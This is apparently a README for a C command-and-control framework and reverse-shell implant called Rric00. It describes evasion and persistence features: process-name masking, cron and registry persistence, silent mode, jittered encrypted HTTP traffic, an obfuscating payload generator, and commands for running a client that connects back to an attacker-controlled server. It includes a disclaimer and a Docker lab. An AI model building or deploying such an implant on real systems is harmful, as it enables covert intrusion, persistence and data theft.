#  Rric00 C2

> **Project:** Advanced Reverse Shell & Command and Control (C2) Framework  
> **Language:** C  
> **Platform:** Cross-Platform (Linux / Windows)  

**Rric00** is a highly stealthy, fully encrypted Command and Control (C2) framework written entirely in C. It is designed to demonstrate advanced evasion, persistence, and secure communication techniques used in modern malware.

⚠️ **DISCLAIMER:** *This project is developed strictly for educational purposes, academic research, and authorized penetration testing. The author(s) assume no liability and are not responsible for any misuse or damage caused by this software. Use only on systems where you have explicit permission.*

---

## 🚀 Features

- **End-to-End Encryption:** Handshake via RSA-2048, followed by AES-256-CBC encrypted communication.
- **Network Evasion:** Traffic is wrapped inside standard HTTP `POST` requests to blend in with normal web traffic.
- **Cross-Platform:** Works on both Linux (POSIX) and Windows.
- **Process Masking:** Automatically disguises its process name in the process list (e.g., as `[kworker/u4:2]` on Linux).
- **Stealth & Persistence:**
  - `SILENT_MODE` disables all console outputs on the client.
  - Automatically installs persistence mechanisms (Cron on Linux, Registry on Windows).
- **File Transfer:** Supports reliable file `upload` and `download` with CRC32 checksums and SHA-256 verification.
- **Jitter / Sleep:** Randomized network sleep intervals to evade time-based network analysis.

---

## 🧠 Architecture

The project consists of two main components:
1. **Server (C2):** The listener that issues commands.
2. **Client (Implant):** The agent that executes commands on the target machine.

```mermaid
sequenceDiagram
    participant C as Client (Implant)
    participant S as Server (C2)
    
    Note over C,S: Initial Connection
    C->>S: TCP Connect (Port 4444)
    
    Note over C,S: Key Exchange
    S->>C: Sends RSA Public Key
    C->>C: Generates AES-256 Key
    C->>S: Sends AES Key (Encrypted with RSA)
    
    Note over C,S: Encrypted Session
    S->>C: Encrypted Command (HTTP POST)
    C->>S: Encrypted Result (HTTP POST)
    
    Note over C,S: Heartbeat (Keep-Alive)
    loop Every N Seconds
        C->>S: HEARTBEAT (Encrypted)
        S->>C: OK (Encrypted)
    end
```

---

## 🛠️ Build & Installation

### Requirements
- `gcc`, `make`
- `OpenSSL` (libssl-dev)
- `zlib` (zlib1g-dev)

### Compile for Linux
To compile both the server and the client natively on Linux:
```bash
make clean
make all
```
*Note: The client is automatically stripped of debug symbols and compiled in `SILENT_MODE`.*

### Compile for Windows (Cross-Compilation)
While designed to be cross-platform, you can cross-compile the Windows client from Linux using MinGW. 
*(Note: Windows build requires `x86_64-w64-mingw32-gcc` and pre-compiled OpenSSL/Zlib for Windows, which is beyond the scope of the default Makefile).*

---

## 💻 Usage

Start the server to listen for incoming connections:
```bash
./server
```

Run the client on the target machine:
```bash
./client <SERVER_IP> <SERVER_PORT>
# Example: ./client 192.168.1.10 4444
```

### Available Commands
Once a connection is established, the `Rric00>` prompt will appear.
- `help` - Show command list
- `sysinfo` - Show target system info (OS, Hostname, User)
- `shell <cmd>` - Execute a system shell command (e.g., `shell ls -la`)
- `proclist` - List running processes
- `netstat` - Show network connections
- `upload <file>` - Upload a file to the target
- `download <file>` - Download a file from the target
- `exit` - Terminate the connection

---

## 🐳 Docker Lab Testing

You can instantly set up an isolated test environment using Docker. This will spawn a server and a client in a virtual network (`172.20.0.0/24`).

1. **Start the environment:**
   ```bash
   sudo make docker-up
   ```
2. **Attach to the Server Console:**
   ```bash
   sudo docker attach $(sudo docker ps -qf "name=server")
   ```
   *(Press ENTER once to see the `Rric00>` prompt)*
3. **Stop the environment:**
   ```bash
   sudo make docker-down
   ```

---

## 🛠️ Payload Generator

For automated payload generation, cross-compilation, and obfuscation, refer to the [Generator Documentation](generator/README.md).
```bash
python3 generator/builder.py --lhost <IP> --lport <PORT> --os linux
```

